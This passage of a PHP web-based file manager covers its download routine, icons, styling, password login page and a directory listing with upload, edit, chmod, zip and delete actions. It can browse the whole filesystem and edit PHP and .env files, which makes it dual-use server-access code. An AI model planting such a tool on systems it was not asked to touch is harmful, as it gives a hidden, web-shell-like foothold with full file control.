    while ( ob_get_level() > 0 ) ob_end_clean();
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . str_replace(['"', "\r", "\n"], '', $name) . '"; filename*=UTF-8\'\'' . rawurlencode($name));
    header('Content-Length: ' . $size);
    header('Content-Transfer-Encoding: binary');
    header('X-Content-Type-Options: nosniff');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('Pragma: no-cache');
    $fp = fopen($abs, 'rb');
    if ( false !== $fp ) { while ( !feof($fp) ) { echo fread($fp, 65536); flush(); } fclose($fp); }
    exit;
}

/* ═══════════════════════════ ICONS ══════════════════════════════ */

function fm_icon( string $name ): string {
    $paths = [
        'folder'   => '<path d="M3 6a2 2 0 0 1 2-2h4l2 2h8a2 2 0 0 1 2 2v10a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V6z"/>',
        'file'     => '<path d="M6 2h8l6 6v14H6z"/><path d="M14 2v6h6"/>',
        'zip'      => '<rect x="4" y="3" width="16" height="18" rx="2"/><path d="M12 3v3M12 9v2M12 14v2"/>',
        'code'     => '<path d="M9 18l-6-6 6-6M15 6l6 6-6 6"/>',
        'image'    => '<rect x="3" y="4" width="18" height="16" rx="2"/><circle cx="9" cy="10" r="2"/><path d="M21 17l-5-5-4 4"/>',
        'up'       => '<path d="M12 19V5M5 12l7-7 7 7"/>',
        'download' => '<path d="M12 3v12M7 11l5 5 5-5"/><path d="M5 21h14"/>',
        'upload'   => '<path d="M12 21V9M7 13l5-5 5 5"/><path d="M5 3h14"/>',
        'edit'     => '<path d="M12 20h9"/><path d="M16.5 3.5a2.1 2.1 0 0 1 3 3L7 19l-4 1 1-4z"/>',
        'trash'    => '<path d="M3 6h18M8 6V4h8v2M6 6l1 15h10l1-15"/>',
        'lock'     => '<rect x="4" y="10" width="16" height="11" rx="2"/><path d="M8 10V7a4 4 0 0 1 8 0v3"/>',
        'scissors' => '<circle cx="6" cy="6" r="3"/><circle cx="6" cy="18" r="3"/><path d="M20 4L8.1 15.9M20 20L8.1 8.1"/>',
        'copy'     => '<rect x="9" y="9" width="12" height="12" rx="2"/><path d="M5 15V5a2 2 0 0 1 2-2h10"/>',
        'paste'    => '<rect x="6" y="4" width="12" height="17" rx="2"/><path d="M9 4V2h6v2"/><path d="M9 12h6M9 16h6"/>',
        'archive'  => '<rect x="3" y="4" width="18" height="5" rx="1"/><path d="M5 9v11h14V9"/><path d="M10 13h4"/>',
        'plus'     => '<path d="M12 5v14M5 12h14"/>',
        'logout'   => '<path d="M9 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h4"/><path d="M16 17l5-5-5-5M21 12H9"/>',
        'save'     => '<path d="M19 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11l5 5v11a2 2 0 0 1-2 2z"/><path d="M17 21v-8H7v8M7 3v5h8"/>',
        'back'     => '<path d="M19 12H5M12 19l-7-7 7-7"/>',
        'home'     => '<path d="M3 9l9-7 9 7v11a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/><polyline points="9 22 9 12 15 12 15 22"/>',
        'filter'   => '<path d="M3 5h18l-7 8v6l-4 2v-8z"/>',
    ];
    $d = $paths[$name] ?? $paths['file'];
    return '<svg class="i" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">' . $d . '</svg>';
}

/* ═══════════════════════════ HEAD / FOOT ════════════════════════════ */

function fm_head( string $title, bool $in_app = true ): void {
?><!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title><?php echo fm_e($title); ?></title>
<style>
:root{
    --bg:#0a0c16; --panel:rgba(20,24,42,.78); --panel2:#171c31; --ink:#eef1ff; --muted:#8a92b8; --line:rgba(138,146,184,.16);
    --brand:#7c9cff; --brand-d:#5f7ef0; --brand-bg:rgba(124,156,255,.12);
    --ok:#34d399; --ok-bg:rgba(52,211,153,.1);
    --err:#fb7185; --err-bg:rgba(251,113,133,.1);
    --warn:#fbbf24; --warn-bg:rgba(251,191,36,.1);
    --accent:#c084fc;
    --grad:linear-gradient(135deg,#22d3ee 0%,#818cf8 50%,#e879f9 100%);
    --shadow:0 12px 32px -14px rgba(0,0,0,.7);
    --r:10px;
}
*{box-sizing:border-box}
body{margin:0;min-height:100vh;color:var(--ink);font:13.5px/1.55 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;
    background:radial-gradient(900px 480px at 8% -12%,rgba(34,211,238,.13),transparent 60%),radial-gradient(800px 480px at 100% 0%,rgba(232,121,249,.11),transparent 60%),var(--bg)}
a{color:var(--brand);text-decoration:none;transition:color .15s}
a:hover{color:#a5b8ff;text-decoration:none}
.i{width:15px;height:15px;vertical-align:-3px;flex:0 0 auto}
.wrap{max-width:1280px;margin:0 auto;padding:20px 16px 60px}

/* login */
.login-card{position:relative;max-width:380px;margin:14vh auto;background:var(--panel);border-radius:16px;box-shadow:var(--shadow);padding:32px 28px;backdrop-filter:blur(14px)}
.login-card::before{content:"";position:absolute;inset:0;border-radius:16px;padding:1px;background:var(--grad);
    -webkit-mask:linear-gradient(#000 0 0) content-box,linear-gradient(#000 0 0);-webkit-mask-composite:xor;mask-composite:exclude;pointer-events:none}
.login-card h1{display:flex;align-items:center;gap:9px;margin:0 0 4px;font-size:18px;color:var(--ink)}
.login-card .sub{color:var(--muted);font-size:12.5px;margin:0 0 20px}
label.lb{display:block;font-size:11px;font-weight:700;letter-spacing:.06em;text-transform:uppercase;color:var(--muted);margin:0 0 6px}
input[type=password],input[type=text],select{width:100%;padding:9px 12px;border:1px solid var(--line);border-radius:var(--r);
    font:inherit;background:rgba(5,7,14,.55);color:var(--ink);transition:border-color .2s,box-shadow .2s}
input[type=password]:focus,input[type=text]:focus,select:focus{outline:none;border-color:rgba(129,140,248,.7);box-shadow:0 0 0 3px rgba(129,140,248,.18)}

/* buttons */
.btn{display:inline-flex;align-items:center;gap:6px;padding:8px 13px;border:1px solid var(--line);background:rgba(255,255,255,.04);
    color:var(--ink);border-radius:9px;font-family:inherit;font-size:12.5px;font-weight:600;line-height:1;cursor:pointer;white-space:nowrap;
    transition:transform .15s,background .15s,border-color .15s,box-shadow .15s}
.btn:hover{background:rgba(129,140,248,.14);border-color:rgba(129,140,248,.55);color:#fff;text-decoration:none;transform:translateY(-1px)}
.btn:active{transform:translateY(0)}
.btn-p{background:var(--grad);border:0;color:#0a0c16;font-weight:700;box-shadow:0 8px 20px -8px rgba(129,140,248,.7)}
.btn-p:hover{background:var(--grad);color:#0a0c16;filter:brightness(1.1);box-shadow:0 10px 24px -8px rgba(232,121,249,.6)}
.btn-d{color:var(--err);border-color:rgba(251,113,133,.28)}
.btn-d:hover{background:var(--err-bg);border-color:rgba(251,113,133,.6);color:var(--err)}
.btn-sm{padding:6px 10px;font-size:12px}
.btn:disabled{opacity:.4;cursor:not-allowed;transform:none}
.btn-w{width:100%;justify-content:center;padding:11px}

/* flash */
.flash{border-radius:var(--r);padding:10px 14px;margin:0 0 12px;font-size:13px;display:flex;gap:9px;align-items:flex-start;border:1px solid}
.flash.ok{background:var(--ok-bg);border-color:rgba(52,211,153,.3);color:var(--ok)}
.flash.err{background:var(--err-bg);border-color:rgba(251,113,133,.3);color:var(--err)}
.flash.info{background:var(--warn-bg);border-color:rgba(251,191,36,.3);color:var(--warn)}

/* topbar */
.topbar{display:flex;align-items:center;gap:10px;flex-wrap:wrap;margin-bottom:14px}
.topbar h1{font-size:18px;margin:0;display:flex;align-items:center;gap:8px;font-weight:800;letter-spacing:-.02em;color:var(--ink)}
.topbar h1 .i{color:#22d3ee}
.topbar h1 .accent{background:var(--grad);-webkit-background-clip:text;background-clip:text;color:transparent}
.topbar .grow{flex:1 1 auto}
.pill{font-size:11px;font-weight:700;background:var(--brand-bg);color:var(--brand);border-radius:999px;padding:3px 10px;border:1px solid rgba(124,156,255,.25)}

/* breadcrumb */
.bread{display:flex;flex-wrap:wrap;align-items:center;background:var(--panel);border:1px solid var(--line);border-radius:var(--r);padding:9px 14px;margin-bottom:12px;box-shadow:var(--shadow);backdrop-filter:blur(12px);font-size:12.5px;font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace}
.bread .abs-path{color:var(--muted);font-size:11px;margin-bottom:4px;width:100%;word-break:break-all}
.bread .crumbs{display:flex;flex-wrap:wrap;align-items:center}
.bread .crumb-seg{display:flex;align-items:center}
.bread .crumb-link{color:var(--brand);padding:3px 7px;border-radius:6px;transition:background .15s;cursor:pointer;text-decoration:none}
.bread .crumb-link:hover{background:var(--brand-bg);color:#a5b8ff;text-decoration:none}
.bread .crumb-link.active{color:var(--ink);font-weight:700;cursor:default;pointer-events:none}
.bread .sep{color:var(--muted);padding:0 2px;opacity:.6}

/* toolbar */
.tools{display:flex;flex-wrap:wrap;gap:8px;align-items:center;background:var(--panel);border:1px solid var(--line);border-radius:var(--r);padding:10px;margin-bottom:12px;box-shadow:var(--shadow);backdrop-filter:blur(12px)}
.tools .sep{width:1px;height:22px;background:var(--line);margin:0 2px}
.tools .field{display:flex;gap:6px;align-items:center}
.tools input[type=text]{width:auto;min-width:100px;padding:6px 10px;font-size:12px}
.tools .grp{display:flex;gap:6px;align-items:center;padding:4px 6px 4px 10px;border:1px solid var(--line);border-radius:10px;background:rgba(0,0,0,.22)}
.tools .grp b{font-size:10px;text-transform:uppercase;letter-spacing:.08em;color:var(--muted);font-weight:800;white-space:nowrap}

/* upload */
.upload-zone{position:relative;border:1.5px dashed rgba(129,140,248,.35);border-radius:var(--r);padding:14px;text-align:center;color:var(--muted);font-size:12.5px;cursor:pointer;margin-bottom:12px;background:rgba(255,255,255,.02);transition:border-color .2s,background .2s,color .2s}
.upload-zone:hover{border-color:rgba(129,140,248,.7);color:var(--ink)}
.upload-zone u{color:var(--brand);text-decoration:none;font-weight:600}
.upload-zone.drag{border:1.5px solid #22d3ee;background:var(--brand-bg);color:#22d3ee}
.upload-zone input[type=file]{display:none}
#upload-bar-wrap{display:none;margin-top:8px}
#upload-bar{height:6px;background:var(--grad);border-radius:4px;width:0%;transition:width .3s}
#upload-status{font-size:11.5px;color:var(--muted);margin-top:5px}

/* clipboard notice */
.clip{display:flex;align-items:center;gap:8px;font-size:12.5px;background:linear-gradient(90deg,rgba(34,211,238,.1),rgba(232,121,249,.1));border:1px solid rgba(34,211,238,.3);color:#67e8f9;border-radius:var(--r);padding:9px 13px;margin-bottom:12px}

/* table */
.panel{background:var(--panel);border:1px solid var(--line);border-radius:var(--r);overflow:hidden;box-shadow:var(--shadow);backdrop-filter:blur(12px)}
table{width:100%;border-collapse:collapse}
thead th{font-size:10.5px;text-transform:uppercase;letter-spacing:.08em;color:var(--muted);background:rgba(255,255,255,.03);text-align:left;padding:10px 14px;border-bottom:1px solid var(--line);font-weight:800}
tbody td{padding:8px 14px;border-bottom:1px solid rgba(255,255,255,.035);vertical-align:middle;font-size:13px}
tbody tr:last-child td{border-bottom:0}
tbody tr{transition:background .12s}
tbody tr:hover{background:rgba(129,140,248,.06)}
tbody tr.sel{background:rgba(34,211,238,.07) !important}
tbody tr.sel td:first-child{box-shadow:inset 3px 0 0 #22d3ee}
td.c{width:36px}
td.sz,td.pm,td.dt{white-space:nowrap;color:var(--muted);font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;font-size:11.5px}
td.pm{width:70px}
td.dt{width:150px}
td.ax{width:104px;text-align:right;white-space:nowrap}
td.sz{width:90px;text-align:right}
.nm{display:flex;align-items:center;gap:9px;min-width:0}
.nm a,.nm span.t{font-weight:550;word-break:break-word;color:var(--ink)}
.nm a:hover{color:#a5b8ff}
.nm.dir .i{color:#fbbf24}
.nm.zip .i{color:#c084fc}
.nm.img .i{color:#34d399}
.nm.code .i{color:#22d3ee}
.nm .i{color:var(--muted)}
.empty{text-align:center;color:var(--muted);padding:44px 12px}
.act{display:inline-flex;align-items:center;justify-content:center;width:28px;height:28px;border-radius:8px;color:var(--muted);border:1px solid var(--line);background:transparent;text-decoration:none;transition:.15s}
.act:hover{background:var(--grad);color:#0a0c16;border-color:transparent;text-decoration:none;transform:translateY(-1px)}
.chip{font-family:ui-monospace,Menlo,Consolas,monospace;font-size:10.5px;background:rgba(255,255,255,.06);border:1px solid var(--line);border-radius:6px;padding:1px 6px;color:var(--muted)}
.foot{font-size:12px;color:var(--muted);margin:12px 2px 0;display:flex;gap:14px;flex-wrap:wrap;align-items:center}
input[type=checkbox]{accent-color:#818cf8;width:14px;height:14px;cursor:pointer}

/* editor */
.ed-wrap{background:var(--panel);border:1px solid var(--line);border-radius:var(--r);box-shadow:var(--shadow);overflow:hidden}
.ed-head{display:flex;align-items:center;gap:10px;flex-wrap:wrap;padding:10px 14px;border-bottom:1px solid var(--line);background:rgba(255,255,255,.025)}
textarea{display:block;width:100%;min-height:62vh;border:0;border-radius:0;padding:14px 16px;font:13px/1.65 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;resize:vertical;background:#06080f;color:#dfe5ff;tab-size:4}
textarea:focus{outline:none}
.ed-foot{display:flex;align-items:center;gap:9px;padding:10px 14px;border-top:1px solid var(--line);background:rgba(255,255,255,.025)}
.ed-foot .hint{margin-right:auto;color:var(--muted);font-size:12px}

@media(max-width:820px){
    td.pm,td.dt{display:none}
    .tools .grp{padding:3px 5px}
    .tools .btn span.lbl{display:none}
    .wrap{padding:12px 10px 40px}
}
</style>
</head>
<body>
<?php
}

function fm_foot(): void {
?>
<script>
(function(){
    /* live filter */
    var f = document.getElementById('fm-filter');
    if (f) {
        f.addEventListener('input', function(){
            var q = this.value.toLowerCase(), n = 0;
            document.querySelectorAll('#fm-body tr[data-name]').forEach(function(tr){
                var hit = tr.dataset.name.indexOf(q) > -1;
                tr.style.display = hit ? '' : 'none';
                if (hit) n++;
            });
            var e = document.getElementById('fm-count');
            if (e) e.textContent = n + ' shown';
        });
    }

    /* selection sync */
    function syncSel(){
        var boxes = Array.prototype.slice.call(document.querySelectorAll('input[name="paths[]"]'));
        var on = boxes.filter(function(b){ return b.checked; });
        boxes.forEach(function(b){ b.closest('tr').classList.toggle('sel', b.checked); });
        var all = document.getElementById('fm-all');
        if (all){ all.checked = on.length > 0 && on.length === boxes.length; all.indeterminate = on.length > 0 && on.length < boxes.length; }
        var rn = document.getElementById('fm-rename');
        if (rn) rn.value = on.length === 1 ? (on[0].dataset.name || '') : '';
        var cnt = document.getElementById('fm-selcount');
        if (cnt) cnt.textContent = on.length ? on.length + ' selected' : '';
    }
    document.addEventListener('change', function(e){
        if (e.target && e.target.name === 'paths[]') syncSel();
        if (e.target && e.target.id === 'fm-all'){
            document.querySelectorAll('input[name="paths[]"]').forEach(function(b){ b.checked = e.target.checked; });
            syncSel();
        }
    });

    /* guard destructive actions */
    var NEEDS_SEL = ['delete','zip','setclip','chmod'];
    document.getElementById('fmform') && document.getElementById('fmform').addEventListener('submit', function(e){
        var btn = e.submitter || document.activeElement;
        var action = btn ? (btn.value || '') : '';
        if (NEEDS_SEL.indexOf(action) === -1) return;
        var checked = document.querySelectorAll('input[name="paths[]"]:checked');
        if (!checked.length) {
            e.preventDefault();
            alert('Please select at least one item first.');
            return;
        }
        if (action === 'delete') {
            if (!confirm('Delete the selected ' + checked.length + ' item(s) permanently?')) {
                e.preventDefault();
            }
        }
    });

    /* editor keyboard shortcuts */
    var ed = document.getElementById('fm-editor');
    if (ed){
        ed.addEventListener('keydown', function(e){
            if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 's'){ e.preventDefault(); ed.closest('form').submit(); }
            if (e.key === 'Tab'){ e.preventDefault(); var s=this.selectionStart,t=this.selectionEnd; this.value=this.value.slice(0,s)+'\t'+this.value.slice(t); this.selectionStart=this.selectionEnd=s+1; }
        });
        var dirty = false;
        ed.addEventListener('input', function(){ if(!dirty){ dirty=true; var w=document.getElementById('fm-dirty'); if(w) w.textContent='· unsaved'; } });
    }

    /* async upload */
    var zone = document.getElementById('upload-zone');
    var fileInput = document.getElementById('upload-input');
    if (zone && fileInput){
        zone.addEventListener('click', function(){ fileInput.click(); });
        zone.addEventListener('dragover', function(e){ e.preventDefault(); zone.classList.add('drag'); });
        zone.addEventListener('dragleave', function(){ zone.classList.remove('drag'); });
        zone.addEventListener('drop', function(e){ e.preventDefault(); zone.classList.remove('drag'); uploadFiles(e.dataTransfer.files); });
        fileInput.addEventListener('change', function(){ uploadFiles(this.files); });
    }

    function uploadFiles(files){
        if (!files || !files.length) return;
        var wrap = document.getElementById('upload-bar-wrap');
        var bar  = document.getElementById('upload-bar');
        var stat = document.getElementById('upload-status');
        if (wrap) wrap.style.display = 'block';
        if (bar)  bar.style.width = '0%';
        if (stat) stat.textContent = 'Uploading ' + files.length + ' file(s)...';

        var fd = new FormData();
        fd.append('t', CSRF_TOKEN);
        fd.append('p', CWD_TOK);
        fd.append('fm_async_upload', '1');
        for (var i = 0; i < files.length; i++) fd.append('file[]', files[i]);

        var xhr = new XMLHttpRequest();
        xhr.open('POST', SELF_URL);
        xhr.upload.addEventListener('progress', function(e){
            if (e.lengthComputable && bar) bar.style.width = Math.round(e.loaded/e.total*100) + '%';
        });
        xhr.onload = function(){
            if (bar) bar.style.width = '100%';
            var d;
            try { d = JSON.parse(xhr.responseText.match(/\{[\s\S]*\}/)[0]); } catch(ex){ d = {ok:false,msg:'Bad response'}; }
            if (stat) stat.textContent = d.msg || (d.ok ? 'Upload complete.' : 'Upload failed.');
            if (stat) stat.style.color = d.ok ? '#22c55e' : '#f87171';
            setTimeout(function(){ location.reload(); }, 1000);
        };
        xhr.onerror = function(){
            if (stat){ stat.textContent = 'Network error during upload.'; stat.style.color = '#f87171'; }
        };
        xhr.send(fd);
    }

    syncSel();
})();
</script>
</body>
</html>
<?php
}

/* ═══════════════════════════ VIEWS ══════════════════════════════════ */

function fm_page_login(): void {
    $https = (!empty($_SERVER['HTTPS']) && 'off' !== $_SERVER['HTTPS']) || (($_SERVER['HTTP_X_FORWARDED_PROTO'] ?? '') === 'https');
    $saved = fm_flash();
    fm_head('File Manager — Sign in');
?>
<div class="wrap">
<div class="login-card">
    <h1><?php echo fm_icon('folder'); ?> <span>File<span class="accent">Manager</span></span></h1>
    <p class="sub">Sign in to manage files on this server.</p>
    <?php if ($saved): ?><div class="flash <?php echo fm_e($saved['type']); ?>"><?php echo fm_e($saved['msg']); ?></div><?php endif; ?>
    <?php if (!$https): ?><div class="flash info">Not served over HTTPS — password travels in clear text.</div><?php endif; ?>
    <form method="post" autocomplete="off">
        <input type="hidden" name="do" value="login">
        <label class="lb" for="pw">Password</label>
        <input type="password" id="pw" name="password" autofocus required>
        <div style="height:14px"></div>
        <button class="btn btn-p btn-w" type="submit"><?php echo fm_icon('lock'); ?> Sign in</button>
    </form>
</div>
</div>
<?php fm_foot(); }

function fm_breadcrumbs( string $dir ): array {
    $crumbs = [];
    $norm = str_replace( ['/', '\\'], DIRECTORY_SEPARATOR, $dir );
    $norm = rtrim( $norm, '/\\' );
    if ( '' === $norm ) {
        $norm = DIRECTORY_SEPARATOR;
    }

    if ( false !== strpos( $norm, ':' ) ) {
        $drive = substr( $norm, 0, 2 );
        $build = $drive . DIRECTORY_SEPARATOR;
        $crumbs[] = [ 'label' => $drive, 'abs' => $build, 'enc' => wmh_enc( $build ) ];
        $rest = substr( $norm, 2 );
        $parts = array_filter( explode( DIRECTORY_SEPARATOR, ltrim( $rest, '/\\' ) ), static function( $s ) {
            return '' !== $s;
        } );
        foreach ( $parts as $part ) {
            $build = rtrim( $build, '/\\' ) . DIRECTORY_SEPARATOR . $part;
            $crumbs[] = [ 'label' => $part, 'abs' => $build, 'enc' => wmh_enc( $build ) ];
        }
    } else {
        $rootAbs = DIRECTORY_SEPARATOR;
        $crumbs[] = [ 'label' => '/', 'abs' => $rootAbs, 'enc' => wmh_enc( $rootAbs ) ];
        $parts = array_filter( explode( DIRECTORY_SEPARATOR, trim( $norm, '/\\' ) ), static function( $s ) {
            return '' !== $s;
        } );
        $build = '';
        foreach ( $parts as $part ) {
            $build .= DIRECTORY_SEPARATOR . $part;
            $crumbs[] = [ 'label' => $part, 'abs' => $build, 'enc' => wmh_enc( $build ) ];
        }
    }

    return $crumbs;
}

function fm_page_app( string $dir ): void {
    $home_abs = wmh_base_cwd();
    $home_tok = wmh_enc($home_abs);
    $cur_tok  = wmh_enc($dir);
    $token    = fm_token();
    $flash    = fm_flash();
    $hide     = (bool) fm_cfg('hide_dotfiles', false);

    $parent_abs = dirname($dir);
    $has_parent = ('' !== $parent_abs && $parent_abs !== $dir && @is_dir($parent_abs));
    $parent_tok = $has_parent ? wmh_enc($parent_abs) : '';

    $items = [];
    $dh    = @opendir($dir);
    if ( false === $dh ) {
        fm_flash('Cannot open folder (permissions?).', 'err');
        fm_redirect(fm_self() . '?p=' . rawurlencode($home_tok));
    }
    while ( false !== ($name = readdir($dh)) ) {
        if ( '.' === $name || '..' === $name ) continue;
        if ( $hide && 0 === strpos($name, '.') ) continue;
        $path = $dir . DIRECTORY_SEPARATOR . $name;
        $is   = is_dir($path) && !is_link($path);
        $st   = @stat($path);
        $items[] = [
            'name'  => $name,
            'abs'   => $path,
            'enc'   => wmh_enc($path),
            'dir'   => $is,
            'size'  => ($is ? 0 : (int)($st['size'] ?? 0)),
            'mtime' => (int)($st['mtime'] ?? 0),
            'perm'  => fm_perm($path),
            'writ'  => is_writable($path),
            'ext'   => $is ? '' : strtolower(pathinfo($name, PATHINFO_EXTENSION)),
            'link'  => is_link($path),
        ];
    }
    closedir($dh);
    usort($items, static function($a,$b){
        if ($a['dir'] !== $b['dir']) return $a['dir'] ? -1 : 1;
        return strnatcasecmp($a['name'], $b['name']);
    });

    $clip        = $_SESSION['fm_clip'] ?? null;
    $writable    = is_writable($dir);
    $bread_parts = fm_breadcrumbs($dir);

    fm_head('File Manager — ' . basename($dir !== '' ? $dir : '/'));
?>
<script>
var CSRF_TOKEN = <?php echo json_encode($token); ?>;
var CWD_TOK    = <?php echo json_encode($cur_tok); ?>;
var SELF_URL   = <?php echo json_encode(fm_self()); ?>;
</script>
<div class="wrap">

<div class="topbar">
    <h1><?php echo fm_icon('folder'); ?> File<span class="accent">Manager</span></h1>
    <span class="pill"><?php echo count($items); ?> items</span>
    <div class="grow"></div>
    <a class="btn btn-sm" href="<?php echo fm_e(fm_self().'?p='.rawurlencode($home_tok)); ?>" title="Go to start folder"><?php echo fm_icon('home'); ?> <span class="lbl">Home</span></a>
    <a class="btn btn-sm" href="<?php echo fm_e(fm_self().'?do=logout'); ?>"><?php echo fm_icon('logout'); ?> <span class="lbl">Sign out</span></a>
</div>

<!-- BREADCRUMB — every segment uses an encrypted wmh_enc path token -->
<div class="bread">
    <div class="abs-path">&#128193; <?php echo fm_e($dir); ?></div>
    <div class="crumbs">
    <?php foreach ($bread_parts as $idx => $bp): ?>
        <div class="crumb-seg">
            <?php if ($idx > 0): ?><span class="sep">/</span><?php endif; ?>
            <?php $isLast = ($idx === count($bread_parts) - 1); ?>
            <?php if ($isLast): ?>
                <span class="crumb-link active" title="<?php echo fm_e($bp['abs']); ?>"><?php echo fm_e($bp['label']); ?></span>
            <?php else: ?>
                <a class="crumb-link"
                   href="<?php echo fm_e(fm_self().'?p='.rawurlencode($bp['enc'])); ?>"
                   title="<?php echo fm_e($bp['abs']); ?>"><?php echo fm_e($bp['label']); ?></a>
            <?php endif; ?>
        </div>
    <?php endforeach; ?>
    </div>
</div>

<?php if ($flash): ?><div class="flash <?php echo fm_e($flash['type']); ?>"><?php echo fm_e($flash['msg']); ?></div><?php endif; ?>
<?php if (!$writable): ?><div class="flash info">This folder is <b>not writable</b> — uploads and new files will fail unless chmod fallback succeeds.</div><?php endif; ?>

<form id="fmform" method="post" enctype="multipart/form-data" action="<?php echo fm_e(fm_self()); ?>">
<input type="hidden" name="t" value="<?php echo fm_e($token); ?>">
<input type="hidden" name="p" value="<?php echo fm_e($cur_tok); ?>">

<div class="tools">
    <div class="grp">
        <b>New</b>
        <div class="field">
            <input type="text" name="name" placeholder="folder / file name" aria-label="Name">
            <button class="btn btn-sm" type="submit" name="do" value="mkdir"><?php echo fm_icon('plus'); ?> <span class="lbl">Folder</span></button>
            <button class="btn btn-sm" type="submit" name="do" value="newfile"><?php echo fm_icon('file'); ?> <span class="lbl">File</span></button>
        </div>
    </div>
    <div class="grp">
        <b>Selection</b>
        <button class="btn btn-sm" type="submit" name="do" value="zip"><?php echo fm_icon('archive'); ?> <span class="lbl">Zip</span></button>
        <button class="btn btn-sm" type="submit" name="do" value="unzip"><?php echo fm_icon('file'); ?> <span class="lbl">Unzip</span></button>
        <button class="btn btn-sm" type="submit" name="do" value="setclip" onclick="this.form.elements['mode'].value='move'"><?php echo fm_icon('scissors'); ?> <span class="lbl">Cut</span></button>
        <button class="btn btn-sm" type="submit" name="do" value="setclip" onclick="this.form.elements['mode'].value='copy'"><?php echo fm_icon('copy'); ?> <span class="lbl">Copy</span></button>
        <input type="hidden" name="mode" value="move">
        <?php if ($clip && !empty($clip['tokens'])): ?>
        <button class="btn btn-sm btn-p" type="submit" name="do" value="paste"><?php echo fm_icon('paste'); ?> <span class="lbl">Paste <?php echo count((array)$clip['tokens']); ?></span></button>
        <?php endif; ?>
    </div>
    <div class="grp">
        <b>Rename</b>
        <input type="text" id="fm-rename" name="newname" placeholder="new name" aria-label="New name" style="min-width:120px">
        <button class="btn btn-sm" type="submit" name="do" value="rename" formnovalidate><?php echo fm_icon('edit'); ?> <span class="lbl">Go</span></button>
    </div>
    <div class="grp">
        <b>Chmod</b>
        <input type="text" name="cmode" value="644" size="5" inputmode="numeric" aria-label="Octal mode" style="width:60px;min-width:0">
        <button class="btn btn-sm" type="submit" name="do" value="chmod" formnovalidate><?php echo fm_icon('lock'); ?> <span class="lbl">Apply</span></button>
    </div>
    <button class="btn btn-sm btn-d" type="submit" name="do" value="delete"><?php echo fm_icon('trash'); ?> <span class="lbl">Delete</span></button>
</div>

<?php if ($clip && !empty($clip['tokens'])): ?>
<div class="clip"><?php echo fm_icon('paste'); ?>
    <span><b><?php echo 'copy' === ($clip['mode'] ?? 'move') ? 'Copy' : 'Cut'; ?></b>:
    <?php echo fm_e(implode(', ', (array)($clip['names'] ?? []))); ?>
    — go to target folder and press Paste.</span>
</div>
<?php endif; ?>
</form>

<!-- DRAG-DROP UPLOAD ZONE -->
<div class="upload-zone" id="upload-zone">
    <?php echo fm_icon('upload'); ?> Drop files here or <u>click to browse</u> — uploads go to current folder
    <input type="file" id="upload-input" multiple>
    <div id="upload-bar-wrap">
        <div style="background:var(--line);border-radius:3px;overflow:hidden">
            <div id="upload-bar"></div>
        </div>
        <div id="upload-status"></div>
    </div>
</div>

<div class="panel">
<table>
<thead>
<tr>
    <th class="c"><input type="checkbox" id="fm-all" aria-label="Select all"></th>
    <th>Name</th>
    <th style="width:90px;text-align:right">Size</th>
    <th style="width:68px">Perms</th>
    <th style="width:148px">Modified</th>
    <th style="width:100px;text-align:right">Actions</th>
</tr>
</thead>
<tbody id="fm-body">
<?php if ($has_parent): ?>
<tr>
    <td class="c"></td>
    <td colspan="5">
        <a href="<?php echo fm_e(fm_self().'?p='.rawurlencode($parent_tok)); ?>">
            <?php echo fm_icon('up'); ?> <b>..</b> <span style="color:var(--muted)">(up one level)</span>
        </a>
    </td>
</tr>
<?php endif; ?>
<?php if (!$items): ?>
<tr><td colspan="6" class="empty">This folder is empty.</td></tr>
<?php endif; ?>
<?php
$editable = ['txt','md','markdown','php','css','scss','js','json','html','htm','xml','svg','yml','yaml','ini','conf','htaccess','htpasswd','sql','sh','env','log','csv','twig','tpl','less','ts','map','po','pot','dist','bak','gitignore','gitkeep','editorconfig'];
foreach ($items as $it):
    $cls = $it['dir'] ? 'dir' : (in_array($it['ext'],['zip','gz','tar','rar','7z'],true) ? 'zip' : (in_array($it['ext'],['jpg','jpeg','png','gif','webp','svg','bmp','ico','avif'],true) ? 'img' : (in_array($it['ext'],$editable,true) ? 'code' : 'file')));
    $ico = 'file';
    if ($it['dir']) $ico='folder';
    elseif ('zip'===$cls) $ico='zip';
    elseif ('img'===$cls) $ico='image';
    elseif ('code'===$cls) $ico='code';
    $edit_ok = !$it['dir'] && in_array($it['ext'],$editable,true) && $it['size'] <= (int)fm_cfg('max_edit',2097152);
?>
<tr data-name="<?php echo fm_e(mb_strtolower($it['name'])); ?>">
    <td class="c"><input type="checkbox" name="paths[]" value="<?php echo fm_e($it['enc']); ?>" data-name="<?php echo fm_e($it['name']); ?>" form="fmform" aria-label="<?php echo fm_e($it['name']); ?>"></td>
    <td>
        <div class="nm <?php echo fm_e($cls); ?>">
            <?php echo fm_icon($ico); ?>
            <?php if ($it['dir']): ?>
                <a href="<?php echo fm_e(fm_self().'?p='.rawurlencode($it['enc'])); ?>"><?php echo fm_e($it['name']); ?></a>
            <?php else: ?>
                <span class="t"><?php echo fm_e($it['name']); ?></span>
            <?php endif; ?>
            <?php if (!$it['writ']): ?><span class="chip" style="color:var(--err)">RO</span><?php endif; ?>
            <?php if ($it['link']): ?><span class="chip">link</span><?php endif; ?>
        </div>
    </td>
    <td class="sz"><?php echo $it['dir'] ? '—' : fm_e(fm_size($it['size'])); ?></td>
    <td class="pm"><span class="chip"><?php echo fm_e($it['perm']); ?></span></td>
    <td class="dt"><?php echo $it['mtime'] ? fm_e(gmdate('Y-m-d H:i',$it['mtime'])) : '—'; ?></td>
    <td class="ax">
        <?php if ($it['dir']): ?>
            <a class="act" href="<?php echo fm_e(fm_self().'?p='.rawurlencode($it['enc'])); ?>" title="Open"><?php echo fm_icon('folder'); ?></a>
        <?php else: ?>
